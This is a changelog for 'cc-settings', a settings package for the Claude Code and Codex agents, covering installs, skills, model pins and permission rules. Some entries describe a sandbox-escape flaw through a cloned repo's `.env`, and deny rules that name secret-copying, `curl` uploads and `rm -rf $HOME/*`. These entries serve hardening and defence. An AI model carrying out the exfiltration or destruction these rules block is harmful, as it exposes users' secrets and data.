- A cloned repo can no longer redirect the Codex hooks to its own code. Bun loads a `.env` from the folder it runs in, and Codex runs hooks in your project, so a `.env` with `PLUGIN_ROOT=.` could have run that repo's scripts outside the sandbox. The generated commands and the hook runner now pass `--no-env-file`.
- The installer writes `hooks.json` only if nothing appeared there since its ownership check, failure recovery never overwrites a file or symlink at that path, and hook generation refuses an unquoted `$PLUGIN_ROOT` or a source path with quote characters.
- The Codex runtime manifest moves to version 14, so earlier versions still describe what they installed.

## [15.43.1] — 2026-10-01

PRs finish CI in about 7 minutes instead of 23. Jobs that repeated other jobs or gave the same answer on every OS are gone, and the slow full Windows suite runs after the merge instead of on every PR.

**Changed:**
- `.github/workflows/ci.yml`: `typecheck` runs on Ubuntu only, since `tsc` output does not depend on the OS.
- `.github/workflows/ci.yml`: `test` runs on Ubuntu and macOS for PRs and adds Windows only on pushes to main.
- `.github/workflows/ci.yml`: `install-e2e` runs on Windows for PRs only. On Ubuntu and macOS it repeated files `test` already runs, and on main the full Windows suite covers it.
- `.claude/AGENTS.md`: the landing note says which Windows checks run on a PR.

## [15.43.0] — 2026-10-01

The adversarial verification skill is now `/poke-holes` instead of `/verify`. Claude Code 2.1.286 tells Claude to run any skill named `verify` right before each code commit, and ours starts a panel of three or four agents, so every commit would have paid for one. Say "poke holes in this", "double check this", or "are you sure?" to reach it as before. Also syncs with Claude Code 2.1.286 and Codex 0.159.3.

**Adopted:**
- Claude Code 2.1.286 pre-commit `verify` guidance: `skills/verify/` is renamed `skills/poke-holes/`, and its eval is renamed `evals/poke-holes-adversarial-panel/`. `verify` joins `TOMBSTONE_SKILLS` in `src/lib/managed-skills.ts`, so setup removes the old folder from `~/.claude/skills/`. The Claude managed-file manifest moves to version 15 and the Codex runtime manifest to version 13, so earlier versions still describe what they installed. The skill no longer lists "verify" as a trigger word.
- References in `README.md`, `MANUAL.md`, `docs/skills.md`, `docs/frontmatter-reference.md`, `docs/claude-vs-codex.md`, `docs/skill-authoring.md`, and the `adhd`, `audit`, `harvest`, `qa`, and `review` skills now name `poke-holes`.

**Docs-only:**
- `docs/settings-reference.md`: the `CLAUDE_CODE_MAX_RETRIES` row notes that from 2.1.286 one retry limit covers a whole model call, at most 14 requests with the defaults.

**Skipped:** `--bare` scoping, the worktree-subagent double CLAUDE.md load fix, task tools in foreground subagents, permission-prompt and list UI changes, secret-redaction, MCP, auth, Remote Control, cloud, VS Code and Claude Tag fixes, and npm plugin source refusal. Codex 0.159.3 adds account security reminders only.

## [15.42.6] — 2026-10-01

The Swift animation rule covers three cases it left open, taken from Paul Hudson's MIT-licensed SwiftUI agent skill (`twostraws/swiftui-agent-skill`). The rest of that skill is a full SwiftUI review checklist; install it as its own plugin rather than copying it here.

**Changed:**
- `rules/swift-animation.md`: on iOS 26 and macOS 26 or later, use the `@Animatable` macro (with `@AnimatableIgnored` for values that cannot interpolate) instead of a hand-written `animatableData`.
- `rules/swift-animation.md`: chain one animation after another through the `completion:` closure of `withAnimation`, not a delayed second call.
- `rules/swift-animation.md`: flag the deprecated `.animation(_:)` that has neither a `value:` nor a body closure.

## [15.42.5] — 2026-10-01

The daily auto-update kept skipping on developer machines. Any untracked file, uncommitted edit, feature branch, or local commit in the cc-settings checkout stopped the run, so a maintainer with one stray folder sat three releases behind without a notification. The job already installs from a fresh isolated clone of official `main`, so the checkout's state never reached the install; it only blocked it.

**Fixed:**
- `src/scripts/auto-update.ts` drops the dirty-tree, staged-index, and history-ancestry gates on the enrolled checkout, along with the `skipped-dirty` and `blocked-history` statuses. The decision to run setup is now only whether official `main` carries a newer version than the installed one (`computeDrift`), so an install from a local branch at or above main's version is never downgraded.
- The origin allowlist, the `CC_EXPECTED_REPO` path pin, the `.git/config` safety check, and the isolated, config-free clone are unchanged. `SECURITY.md` and `docs/install.md` describe the result.
- `tests/auto-update-script.test.ts` proves a modified, staged, untracked, or feature-branch checkout still installs and is left byte-for-byte untouched. The two tests that asserted the removed gates are deleted as an intentional contract change.

Reaches an existing install on the next `bash setup.sh`.

## [15.42.4] — 2026-09-30

The `knowledge-hint` hook no longer shows notes from one project while you work in another. Team-knowledge notes can now carry a `scope` (the repo names they apply to) and a `verified` date. The `/share-learning` skill now writes tags that match what an agent actually types and opens each note with its rule.

**Changed:**
- `src/lib/knowledge-index.ts`: `parseIndexMarkdown` reads an optional ` · scope: a, b` suffix, placed before the tags. `scope` is optional in the cache schema, so existing caches still validate.
- `src/lib/knowledge-hint.ts`: `rankNotes` drops a scoped note unless the current repo is in its scope. It resolves the repo only when a scoped note would otherwise be shown. `repoNamesFrom` derives the names from the origin remote and the checkout folder.
- `src/hooks/knowledge-hint.ts`: finds the repo from the payload's `cwd` with a 2 s bounded git call. Outside a git repo, scoped notes stay hidden.
- `src/schemas/knowledge.ts`, `src/lib/lint-knowledge.ts`: `scope` must list repo names. `verified` must be a real `YYYY-MM-DD` date and not in the future, and it warns after 180 days. `schemas/knowledge.schema.json` is regenerated.
- `skills/share-learning/SKILL.md`: guidance for identifier tags, `scope`, and `verified`. The body opens with the rule.
- `docs/knowledge-system.md`: documents the new fields and the index line format.
- Tests for the scope parser, the ranker, `repoNamesFrom`, a hook run inside and outside a repo, and the new lint rules.

## [15.42.3] — 2026-09-30

The status report no longer flags `ENABLE_PROMPT_CACHING_1H` as unset. v15.2.0 retired that variable in favor of the `promptCacheTtl` settings keys and v15.3.0 removes it from existing installs, so every status run since then showed one false "unset" warning.

**Changed:**
- `src/lib/status.ts`: `EXPECTED_ENV_VARS` drops `ENABLE_PROMPT_CACHING_1H`.
- `docs/troubleshooting.md`: what "Claude managed destination collision: src/node_modules" means (an install killed after copying files and before writing the sentinel) and how to recover.
- `docs/cache-strategy.md`: the TTL section names the `promptCacheTtl` and `subagentPromptCacheTtl` settings keys cc-settings sets, not the retired env var.

## [15.42.2] — 2026-09-30

The review-queue hook now has a test for the case where HEAD moves without a Claude commit, such as a pulled-down merge. Before, only the pure function was tested, so a broken hook wiring would have passed CI. Follows up the tests audit from 2026-09-28, which is now committed with the other audits.

**Changed:**
- `tests/review-queue.test.ts`: runs the hook against a temp git repo, commits between two `git pull` calls, and checks the queue drains to 0.
- `docs/audits/tests-audit-2026-09-28.md`: added.

## [15.42.1] — 2026-09-30

Notes posted with `/share-learning` now include the one-line `summary` that team-knowledge requires. Without it, every new note failed the team-knowledge lint and showed up in `INDEX.md` as a cut-off first body line, which is all the `knowledge-hint` hook shows an agent before it decides to open the note. Closes #170.

**Changed:**
- `skills/share-learning/SKILL.md`: the note template and frontmatter list include `summary` (one line, at most 160 characters, no `·`, `"` or `\`, states the rule rather than the story). The body opens with the rule. The template assigns the note with a quoted heredoc, so quotes, backticks, and `$` in the note stay literal.
- `src/schemas/knowledge.ts`: `summary` is required, with the same limits team-knowledge's lint enforces; `schemas/knowledge.schema.json` is regenerated.
- `src/scripts/new-note.ts`: scaffolds an empty `summary`, which fails lint until it is filled in.
- `docs/knowledge-system.md`: the frontmatter contract documents `summary`.
- `tests/lint-knowledge.test.ts`: cases for a missing, empty, too-long, and `·`-containing summary; the existing fixtures carry a summary so each case checks only its own rule.

## [15.42.0] — 2026-09-30

Adds the scroll, WebGL, and React Compiler rules from the harbor website findings (#168). Agents on harbor kept shipping these mistakes and a person had to catch them in review. Each rule is one line; the linked team-knowledge note holds the evidence.

**Added:**
- `rules/react-perf.md` "Frame loops": write `transform`/`opacity` on the moving node instead of a custom property that feeds layout; gate infinite animations and per-frame writes on visibility; a "can't be avoided" comment on a layout read is a claim to test, not a waiver; no `toDataURL()` images in styles.
- `profiles/webgl.md`: Lenis runs at Tempus order -1 and scroll readers run after it; WebGL objects follow a DOM box; no hamo measurement hooks inside `WebGLTunnel` children; values that must cancel share scroll, rounding, and event. The Tempus and vanilla Lenis examples now use the current `order` API (lower runs first). The old example said higher runs first.
- `rules/react.md`: a ref in a `useEffect` dependency array means the effect should not exist; destructure refs carried in an object to `*Ref` names; breakpoint visibility through `desktop-only` / `mobile-only`, not `useMediaQuery`.
- `rules/style.md`: Satus routes compose in `page.tsx` as server components; strip `<filter>` from Figma SVG exports.
- `agents/reviewer.md`: three questions on scroll-driven writes, DOM boxes for WebGL, and Tempus order.

## [15.41.1] — 2026-09-30

`.claude/AGENTS.md` now names `ci-gate` as the only check a cc-settings PR needs before merging. The org ruleset "Default branch gate" requires it on every repo's default branch; `darky/review` is not required by any ruleset and can stay pending without blocking the merge.

**Changed:**
- `.claude/AGENTS.md`: the Landing line.
- `skills/cc/SKILL.md`: the sync-mode landing note.
- `upstream/codex-manifest.json`: synced to Codex 0.159.2. Nothing to adopt; 0.159.1 makes GPT-6.1 Sol the catalog default, which the bridge already pins, and 0.159.2 is a Windows-only fix.

## [15.41.0] — 2026-09-29

Your own global instructions now have a home that survives updates: `~/.claude/personal.md`. The installed `~/.claude/CLAUDE.md` imports it last, so it loads in every Claude Code session and subagent. Setup creates it once and never replaces, backs up, rolls back, or removes it. Edits to `~/.claude/CLAUDE.md` itself are still saved to `backups/` and replaced on the next install; the warning and the auto-update log now point at `personal.md`. Codex does not read the file.

**Added:**
- `CLAUDE-FULL.md`: a closing "Personal instructions" section with `@personal.md`.
- `src/lib/claude-install-ownership.ts`: `ensurePersonalInstructionsFile` writes a short stub with an exclusive create, only on a full install, and the file is never recorded in `managed_files`.
- `tests/install-e2e.test.ts`: fresh install creates the stub; an edit survives reinstall with no backup; rollback and uninstall leave it.

**Docs:**
- `docs/install.md`: a row for `personal.md`; the `CLAUDE.md` row describes the backup instead of the collision stop it had before 15.39.3; adding a TypeSafe key later uses `claude plugin configure --values-stdin`.
- `README.md`: "What it leaves alone" names `personal.md`.

**Files changed:**
- CLAUDE-FULL.md
- README.md
- docs/install.md
- src/lib/claude-install-ownership.ts
- src/scripts/auto-update.ts
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- tests/install-e2e.test.ts

## [15.40.1] — 2026-09-29

The Windows test job passes again, and the docs say that main takes changes only through a PR.

**Fixed:**
- `tests/claude-bridge.test.ts`: the fake `claude` gets a `.cmd` entry point through `prependTestPath`, so Windows finds it on PATH, and its log paths go through `gitBashPath`.
- `tests/delegation-detector.test.ts`: sets `USERPROFILE` next to `HOME`, because `homedir()` reads `USERPROFILE` on Windows and the settings-env test never saw its fixture.
- `tests/plugin-key-stdin.test.ts`: runs on Windows too, with the same helpers, instead of skipping there.

**Docs:**
- `.claude/AGENTS.md`: main is protected; changes land through a PR that passes `ci-gate` and `darky/review`, merged by hand.
- `skills/cc/SKILL.md`: the sync mode no longer claims it never opens a PR.

**Files changed:**
- .claude/AGENTS.md
- skills/cc/SKILL.md
- tests/claude-bridge.test.ts
- tests/delegation-detector.test.ts
- tests/plugin-key-stdin.test.ts
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json

## [15.40.0] — 2026-09-29

Sync with Claude Code 2.1.285 and Codex 0.159.0. The TypeSafe key no longer appears in process arguments during setup.

**Adopted:**

- **The key reaches the fast-jev plugin on stdin** (Claude Code 2.1.285, `src/lib/claude-install-settings.ts`). Setup stores it with `claude plugin configure fast-jev-compaction@fast-jev-compaction --values-stdin` instead of `claude plugin install … --config apiKey=<key>`. Other accounts on a machine can read process arguments through `ps`, so the old form briefly exposed the key. On a Claude Code older than 2.1.285 the configure call fails and setup falls back to the argument form with a warning.
- **`allowedProviders` managed setting** (2.1.285, `src/schemas/settings.ts`). Limits which API providers a machine may use. Added to the strict schema so a managed-settings file that sets it still parses.
- **`CLAUDE_CODE_DISABLE_WEB_FETCH` and `CLAUDE_CODE_NONSTREAMING_TIMEOUT_RETRIES`** (2.1.285). Tracked and documented; cc-settings sets neither.
- **Status line spend fields** (2.1.284, `src/hooks/statusline.ts`). `rate_limits.spend_limit` gains `used_usd`, `limit_usd`, and `period` in the payload type. No segment displays them yet.

**Docs:**

- Ultracode is its own `/effort` toggle that stays on at any effort level and does not force `xhigh` (2.1.284). `CLAUDE-FULL.md` and `docs/settings-reference.md` say so.
- Sessions with no configured permission mode start in auto mode (2.1.284, 2.1.285). cc-settings sets no `defaultMode`, so installs get auto mode.
- Background Bash commands stop at their timeout, 30 minutes by default and 2 hours at most (2.1.285).
- `/cc sync` opens a PR instead of pushing to main, which now requires the `ci-gate` workflow and the `darky/review` check.

**Codex:** nothing to adopt beyond GPT-6.1 Sol, already pinned in 15.39.5. `tui.prompt_suggestions` and the bundled `plugin-creator` skill were removed upstream; cc-settings used neither.

**Files changed:**

- `src/lib/claude-install-settings.ts`
- `tests/plugin-key-stdin.test.ts`
- `src/schemas/settings.ts`
- `src/hooks/statusline.ts`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `CLAUDE-FULL.md`
- `skills/cc/SKILL.md`

## [15.39.5] — 2026-09-29

Codex execution work now runs on GPT-6.1 Sol, which Codex CLI 0.159.0 lists as its latest workhorse model and calls GPT-6 Sol "previous generation".

- The bridge's `exec` default is `gpt-6.1-sol`. `review` and `ask` stay on `gpt-6-astra`. `--model` and `CODEX_EXEC_MODEL` still override it.
- Native Codex agents mapped from the Sonnet tier (implementer, explore, reviewer, and the other execution roles) are written with `gpt-6.1-sol`. Haiku-tier agents stay on `gpt-6-luna`.
- Existing installs pick up the new agent model on the next `setup.sh` run or auto-update.

## [15.39.4] — 2026-09-29

Contributors without a working Codex CLI can commit again. The "Codex command policy" and "Codex CLI package acceptance" tests in `tests/plugin-manifest.test.ts` ran whenever something named `codex` was on PATH, including proxy shims such as cmux's, which answer with exit 127. Those tests sit in the pre-commit invariants hook, so the failure blocked every commit.

- Both blocks now skip unless `codex --version` runs and prints a real Codex banner (`codexCliAvailable`).

## [15.39.3] — 2026-09-29

`setup.sh` no longer stops when `~/.claude/CLAUDE.md` or `~/.claude/AGENTS.md` differs from what cc-settings installed. It saves the current file to `~/.claude/backups/<name>.user-edit-<timestamp>`, prints that path, and installs the new version. Before, a hand edit, a deleted file, or an install from a clone with uncommitted changes to `CLAUDE-FULL.md` failed with "destination collision" or "missing or modified", and the only way out was restoring bytes by hand.

- Only these two instruction files get this treatment. Hooks, scripts, agents, and generated ownership files still fail closed when modified.
- `--migrate-only`, uninstall, and rollback keep the strict check.
- The daily auto-update checks for new backups after setup and names the replaced file in its desktop notification, since setup's own warning only reaches the log.
- A first install over a personal `~/.claude/CLAUDE.md` or `AGENTS.md` now backs it up and installs, where it used to stop with "destination collision".

## [15.39.2] — 2026-09-29

`~/.claude/settings.json` is readable only by its owner once it holds a TypeSafe key, as `docs/install.md` already promised. Since 15.21.3 the installer wrote the key into a file every account on the Mac could read (mode 644), because each settings write went through a fresh temp file created with default permissions and renamed over the target.

- `atomicWriteString` keeps the target's existing permission bits on a rewrite, and takes an explicit `mode` for callers that need one. A new file still gets the default.
- Writing the key sets the file to 600. A reinstall on a machine whose key is already in the settings `env` block tightens the file too, so existing installs are fixed by the next `setup.sh` run or auto-update.
- Setup tightens `settings.json` to 600 after the `claude plugin` step, whenever the file holds the key and whatever source the key came from, so a key exported in the shell or injected by a Claude Code session is covered too.
- The other copies of the key are owner-only as well: `.cc-settings-baseline.json` (which stores the merged settings), the `backup-*.tar.gz` archives, and the `backups/` directory. Setup also tightens a `backups/` directory and archives left at 755 and 644 by earlier installs.
- Exposure was limited to Macs with more than one account: a single-user machine has no other account to read the file. Keys do not need rotating unless the machine is shared.

## [15.39.1] — 2026-09-29

The Tech Stack in `AGENTS.md` now says what it always meant: its entries are defaults, not mandates. A project's config and lockfile win, and new work that departs from a default says why in the PR. Taken from Martin Fowler's [Sensible Default](https://martinfowler.com/bliki/SensibleDefault.html): "do these practices, or do better, and be prepared to explain why."

- The Bun-only rule names its real exceptions. `npx react-doctor` and `npx deslop` join `npx expo`, since `/proof-of-work` and the permission allowlist already run them through `npx` to resolve the lockfile-pinned binary.
- `/ship` per-commit validation runs `bunx tsc --noEmit && bunx biome check .` instead of `npx tsc`.
- `/audit` calls the deslop probe as `npx deslop`, matching `/proof-of-work` and the allowlist, instead of `npx deslop-cli`.
- To stay inside the `AGENTS.md` byte ceiling, the `SHORTCUT:` paragraph drops its two tooling pointers (`bun run lint:shortcuts` and `/audit debt`). CI still enforces the linter, and the `/audit` description still lists the debt ledger.

## [15.39.0] — 2026-09-29

`/audit` can now run every vertical at once. Say "full audit", "audit everything", or name two or more areas ("performance, code quality, and security") and it runs every applicable mode in parallel and ships one merged, ranked report. Before this, the router picked one mode per run, and security was easy to miss because Codebase mode does not hunt for it.

- **Full mode.** The coordinator maps the repo once, then selects modes from evidence. Codebase, Threat-Model, and Debt always run. Performance runs when something can be measured, Tests when a suite exists, Docs when docs exist beyond a README, SEO for public websites, and Motion when an animation library is installed. Process runs only on request. It asks one question round up front (the mode list plus the threat-model and performance questions) so no reader stops mid-run.
- **One reader per mode, launched together.** Threat-Model runs on `security-reviewer`. Readers return findings and write nothing; the coordinator deduplicates across modes, ranks on one scale, and runs the cross-model and team-knowledge passes once.
- **One report.** `docs/audits/full-audit-YYYY-MM-DD.md` opens with a coverage table (ran, skipped with the reason, or available), then the merged summary, the first 10 to act on with their executor, and one section per mode.
- The `/audit` description gains the "full audit" trigger and stays inside the description byte budget. MANUAL now lists Full and Tests among the audit modes.
- New eval case: `evals/audit-full-coverage`.

## [15.38.1] — 2026-09-29

The README now teaches day-to-day use, not only installation. New team members get a short path: install, run one read-only task, then learn the daily loop.

- **The daily loop.** One table covering understand, plan, fix, build, check, prove, ship, and pause, with what to say, the skill to pin, and what comes back.
- **Set up the projects you work in.** `/dr-init` for new projects, a project `AGENTS.md` for project instructions, `/cc migrate` for repositories that still have a `CLAUDE.md`, and `/project` for issue-driven work.
- **Habits that change results.** Seven habits: outcome-first prompts, one task per session, handoff and checkpoint, effort, second opinions, the statusline, and inspecting before guessing.
- **Make it better for everyone.** `/share-learning`, `/harvest`, `/retro`, and the short contributor checklist.
- **Keep it current.** Update, auto-update, status, and rollback in one place.

## [15.38.0] — 2026-09-29

`/autoresearch` now tells you whether a prompt change generalizes, instead of only whether it scores better on the inputs it was tuned against. Adapted from Anthropic's eval hill-climbing guidance:

- **Held-out inputs.** `RESEARCH.md` gains a `## Held-out Inputs` section. The loop scores it every round but never reads its outputs. A round is kept only when the held-out score also rises; a change that improves only the training inputs reverts with status `overfit`. `/autoresearch` derives 2 held-out inputs at setup when a seed has none, which is always the case for a `/harvest` seed.
- **Measured noise floor.** The baseline now runs twice on the unchanged skill. If the two runs differ by `min_improvement` or more, the loop doubles `samples` once, then raises `min_improvement` to the measured noise, so a round cannot be kept on judge randomness. A baseline at 0.95 or higher stops setup and asks for harder inputs, because the eval has no room to show an improvement.
- **Judge check and baseline review.** The baseline re-scores each training output and lists checklist items whose verdict flips on identical output, plus inputs that score 0 on every sample. Before round 1 the user sees one scored output with these lists and confirms the judge matches their own reading.
- **Stall review.** After `stall_rounds` (default 3) rounds without a kept change, the loop sorts the remaining failures into ambiguous inputs, checklist bugs, harness errors and real skill failures. It fixes the first three in `RESEARCH.md`, re-measures the baseline, and aims later mutations only at real failures.

The final report leads with the held-out score against the baseline, and calls a gain no larger than the noise floor "no measurable change". `lint:research` warns on a missing held-out section, errors on an empty one, and checks `stall_rounds` is numeric. New eval case: `evals/autoresearch-adds-held-out`.

`evals/harvest-workflow` now passes a run where `/harvest` finds no evidence of the described session, writes nothing, and labels its draft as unverified. That is correct behavior in the eval's empty sandbox, and the grader had been failing it on every pre-push run.

## [15.37.4] — 2026-09-29

Nothing changes for users. codebase-memory-mcp is parked, and the disabled placeholder engine that stood in for it is gone, along with the pinned-binary download path only it used. No install ever used either.

**Removed:**
- The `codebase-memory` engine descriptor, the `download` install method, `src/lib/engine-pin.ts`, and the session-start engine-pin check in `verify-hooks`. `download-verify.ts` stays; `pinned-tools.ts` uses it for `tldr-code`.
- Managed-file manifest versions move to 14 (Claude) and 12 (Codex runtime) because `engine-pin.ts` is no longer shipped. Older versions still list it, so ownership and rollback of earlier installs are unchanged.

**Evaluation notes for codebase-memory-mcp v0.11.0 (2026-09-29), so the next evaluation starts from data:**
- It cannot back the `tldr` server. Its 17 tool names differ from the 18 `mcp__tldr__*` names the contract fixes.
- Release assets are archives. The binary is about 303 MB with bundled embeddings.
- On cc-settings it indexed 7,432 nodes in 13.6 s. It found 3 of 4 real callers of `resolveEngine` (it missed a call made through a module object) and 2 of 2 for `downloadAndVerify`.
- MCP `initialize` took 10-24 s with a cold shared daemon (about 80% of one core) and about 4 s with a warm one. The idle daemon uses about 15 MB. Tool schemas total 17 KB.
- The daemon serves a web UI on localhost:9749 by default.
- Its own `install` command writes hooks and instructions into every agent config, so cc-settings must never run it.
- Parked for the startup costs above.

## [15.37.3] — 2026-09-29

The `tldr` code-intelligence tools work again. Every `mcp__tldr__*` call was returning "Could not build a TypeScript program" on every install.

**Fixed:**
- The native-ts engine loads the TypeScript compiler at runtime, but `typescript` was only a devDependency, and the installer runs `bun install --production`, which skips those. `typescript` is now a regular dependency. The installer removes its `tsc`/`tsserver` bin links after installing, since the runtime integrity check rejects symlinks and nothing runs those CLIs.
- A new test fails when any shipped `src/` file imports a package that isn't in `dependencies`, so the same gap can't come back with a different package.

## [15.37.2] — 2026-09-29

`./setup.sh` works again on installs made before 15.37.0. It failed with "missing: skills/audit/references/test-audit.md".

**Fixed:**
- 15.37.0 added the `/audit tests` checklist to install manifests that had already shipped, so the installer treated the file as owned but missing on every existing install. The file now lives in a new manifest version (Claude v13, Codex runtime v11), and the shipped versions are back to exactly what 15.36.1 installed.
- A test pins a hash of every shipped manifest version, so adding a file to one fails in CI instead of on a user's machine.

## [15.37.1] — 2026-09-28

The first `/audit tests` run on cc-settings: two coverage gaps closed and 14 low-value tests removed.

**Added:**
- A test that runs `installSettings` against a temp HOME with a user hook carrying a field the schema does not model, and checks that verify-hooks still reports a match. It fails if the installer fingerprints the zod-stripped settings instead of the raw ones.
- A test that runs `runClaudePrint` against a fake `claude` binary and checks the prompt arrives on stdin and never on argv.

**Removed:**
- `tests/setup.test.ts` (tested only zod) and `tests/context-continuity-gaps.test.ts` (duplicated `session-continuity.test.ts`; its two unique assertions moved there).
- Duplicate or vacuous cases in `scripts-smoke`, `light-profile`, `plugin-manifest`, `codex`, `version-delta`, `install-e2e`, `permissions-check`, `team-knowledge`, `plugin-key-redaction`, and `profile-schema`, each folded into the test that owns the behavior where it asserted anything unique.
- The `export` on `LATER_KEY_COMMAND`, which only a removed test used.

**Changed:**
- `/audit tests` requires the covering test's assertion to be quoted in the evidence record, not just its line number. Two of the first run's findings cited covering tests that did not assert the same thing.

## [15.37.0] — 2026-09-28

`/audit tests` finds tests that cost maintenance without guarding behavior, and the `tester` agent checks every new test against the same list before writing it.

**Added:**
- `/audit tests`, a ninth audit mode. It hunts 15 junk-test patterns (T1–T15: assertion-free probes, self-computed expectations, mocks that return the asserted answer, source greps, copied inventories, test-only exports, and more), keeps anything that guards a real contract, and requires a filled evidence record before it recommends deleting a test. Adapted from openclaw's `test-audit` skill.
- `skills/audit/references/test-audit.md` holds the patterns, the retention bar, the evidence record, and a four-question authoring gate.
- Eval case `audit-tests-junk`.

**Changed:**
- The `tester` agent runs the four-question authoring gate and the T1–T15 check before adding or changing a test.

## [15.36.1] — 2026-09-28

Agents stop writing `! bash` handoff scripts for the cleanup commands 15.36.0 allowed.

**Changed:**
- `CLAUDE.md` Autonomy tells agents to run `git reset --hard`, `git clean -f`, `git worktree remove --force`, `git push --force-with-lease` to a feature branch, `gh api` DELETE, and `gh release delete` themselves. "Always ask" now covers a plain `--force` push or any force-push to `main` or `master`, and the handoff example list names only commands that stay denied.
- The Codex instructions say the same for Codex, and that `git push` and `gh api` ask for approval there instead of going to a handoff script.
- `docs/settings-reference.md` no longer lists the allowed cleanup commands as denied.

## [15.36.0] — 2026-09-28

Subagents now run on Claude Sonnet 5.5, and agents run routine git and GitHub cleanup themselves instead of handing it back as a `! bash` script.

**Changed:**
- The execution tier is `claude-sonnet-5-5`: `CLAUDE_CODE_SUBAGENT_MODEL` and the `implementer`, `tester`, `scaffolder`, `explore`, `deslopper`, `reviewer`, and `codex-verifier` agents. It costs the same as Sonnet 5 and is faster with fewer tokens per task. The full ID is pinned because Claude Code 2.1.284 still resolves `sonnet` to Sonnet 5. `planner`, `maestro`, and `security-reviewer` stay on Opus 5.5, which is stronger at review-shaped judgment.
- The quota steer and the Fable model-switch guard point to `/model claude-sonnet-5-5` for routine turns, and the skill evals and `/autoresearch` default to it. `bun run tokens` prices it, and the Codex installer maps it to `gpt-6-sol`.
- `git push --force-with-lease`, `git reset --hard`, `git clean -f`, `git worktree remove --force`, `gh api` DELETE calls, and `gh release delete` are allowed for Claude. Codex allows the reset, clean, worktree, and release commands; force-with-lease and `gh api` still prompt, because its prefix rules cannot see a push destination or an API endpoint. Plain `--force` stays denied.
- The safety-net hook blocks force-with-lease toward `main` or `master`, whether named (`main`, `HEAD:refs/heads/main`) or implied by pushing from that branch, and blocks `gh api` DELETE on a repository root endpoint, which would delete the repo.
- The installer prunes the retired deny rules from `deny` on existing installs. The same rule in a user's `ask` or `allow` list, or a user's own variant, is kept.

## [15.35.0] — 2026-09-26

The advisor is on by default: every session and subagent can consult Fable 5.1 at decision points, and the agents that do long work are told when to ask.

**Added:**
- `"advisorModel": "claude-fable-5-1"` in `config/10-core.json`. Fable 5.1 is the only advisor every model we run accepts: the Fable 5.1 default, the Opus 5.5 agents, and the Sonnet 5 subagents. The full ID is pinned because a Fable 5.1 session silently drops a Fable 5 advisor, and the `fable` alias follows Claude Code's default.
- `implementer`, `tester`, and `maestro` consult the advisor, when it is available, before committing to an approach, after a second failed attempt, and before reporting done. Claude Code has no setting to force advisor calls, so the prompts ask for them.

**Changed:**
- `docs/agent-models.md` "Advisor" matches the current docs: an Opus 5.5 pairing row, `/advisor` working in `-p` and the Agent SDK since v2.1.260, what happens to an advisor the main model can't pair with, the flag-fetch requirement, and how to turn it off when quota is tight.

**Files changed:**
- `config/10-core.json`
- `agents/implementer.md`, `agents/tester.md`, `agents/maestro.md`
- `docs/agent-models.md`, `docs/settings-reference.md`
- `src/setup.ts`, `package.json`, `.claude-plugin/plugin.json`, `.codex-plugin/plugin.json`

## [15.34.0] — 2026-09-26

Sync with Claude Code v2.1.283 and Codex v0.157.1, plus a fix for permission deny rules that never matched.

**Adopted:**
- `maxProseWidth` (Claude Code 2.1.282) in `src/schemas/settings.ts` and `docs/settings-reference.md`. It caps prose width in wide terminals. cc-settings leaves it unset.
- `attribution: false` (2.1.281) in the settings schema. `config/10-core.json` keeps the object form, because older CLI versions skip a settings file that holds the boolean.
- Managed settings `availableModelsMatch` and `deniedModels` (2.1.283) and `allowClaudeInChromeWithManagedMcp` (2.1.282) in the settings schema, so managed files that use them still pass the strict parse.
- `CLAUDE_CODE_DISABLE_DANGEROUS_RM_TIMEOUT` (2.1.281) in the manifest and the env table.

**Fixed:**
- 45 permission deny rules in `config/30-permissions.json` never fired. Claude Code reads a rule that mixes an inner `*` with a trailing `:*` as a literal prefix, so `curl` uploads, `curl -o` downloads, `cp`/`mv` of secret directories and shell rc files, `find -exec`, and `rm -rf $HOME/*` passed the deny list. They now end in a bare `*`. `docs/settings-reference.md` and the `permissions-check.ts` comments match.
- Five places still said Codex execution runs on GPT-5.6 Sol after 15.29.0 moved it to GPT-6 Sol. Codex 0.156.1 now ships GPT-6 Sol and Luna.

**Docs:**
- The native AGENTS.md read now also works on Bedrock, Vertex, Foundry, LLM gateways, and with telemetry off (2.1.281). `docs/settings-reference.md` and `/cc migrate` no longer list those as blockers.
- `CLAUDE_CODE_AUTO_MODE_SERVER` now also applies on a direct API connection (2.1.281). `CLAUDE_CODE_GATEWAY_HINT_HEADERS` now also sends `x-claude-code-prompt-id` (2.1.283).
- `MANUAL.md` mentions `/doctor prompt-audit` (2.1.283).

**Files changed:**
- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `config/30-permissions.json`
- `src/lib/permissions-check.ts`
- `src/lib/codex.ts`
- `src/lib/codex-install-state.ts`
- `docs/settings-reference.md`
- `docs/codex-bridge.md`
- `codex/AGENTS.append.md`
- `CLAUDE-FULL.md`
- `MANUAL.md`
- `skills/cc/SKILL.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `upstream/codex-manifest.json`
- `src/setup.ts`, `package.json`, `.claude-plugin/plugin.json`, `.codex-plugin/plugin.json`

## [15.33.0] — 2026-09-24

Every skill now has an eval case, a push runs the evals for the skills it changes, and a repeat install spends about 5 seconds on plugins instead of 17.

**Added:**
- `evals/`: 41 `claude plugin eval` cases covering all 38 skills, each tagged with the skill it exercises.
- `bun src/scripts/eval-changed.ts` and a repo-local pre-push hook: before `git push`, run the cases for skills changed since upstream (one run each, capped at $5), and block on a failing case or a changed skill with no case. A missing CLI, auth failure, or cost ceiling warns instead of blocking.
- `lint:skills` fails when a skill has no eval case.
- Installer progress lines for each plugin step, the time taken by any step over 2 seconds, and a line before each dependency install.

**Changed:**
- The installer checks installed plugins and registered marketplaces first and skips the ones already current. If that check fails, it runs every step as before.
- `/codex` does the delegated task itself when the bridge is unavailable, instead of asking which fallback to use.
- `/autoresearch`'s standalone Codex section now tells Claude Code to continue. The old "Stop here in standalone Codex" opener sometimes made Claude stop, or treat the skill as injected text.

**Fixed:**
- Plugin updates never reached existing installs: `claude plugin install` reports success on an installed plugin without upgrading it. The installer now runs `claude plugin update` for an installed plugin that is behind.

## [15.32.0] — 2026-09-24

Agents now default to E2E tests and stop writing unit tests for code that already exists.

**Added:**
- AGENTS.md "E2E-First Testing": prefer E2E tests as the only tests, end each with a verifiable, repeatable artifact, never write unit tests after the code, and write down the failure modes before the code when a system must be tested in isolation.

**Changed:**
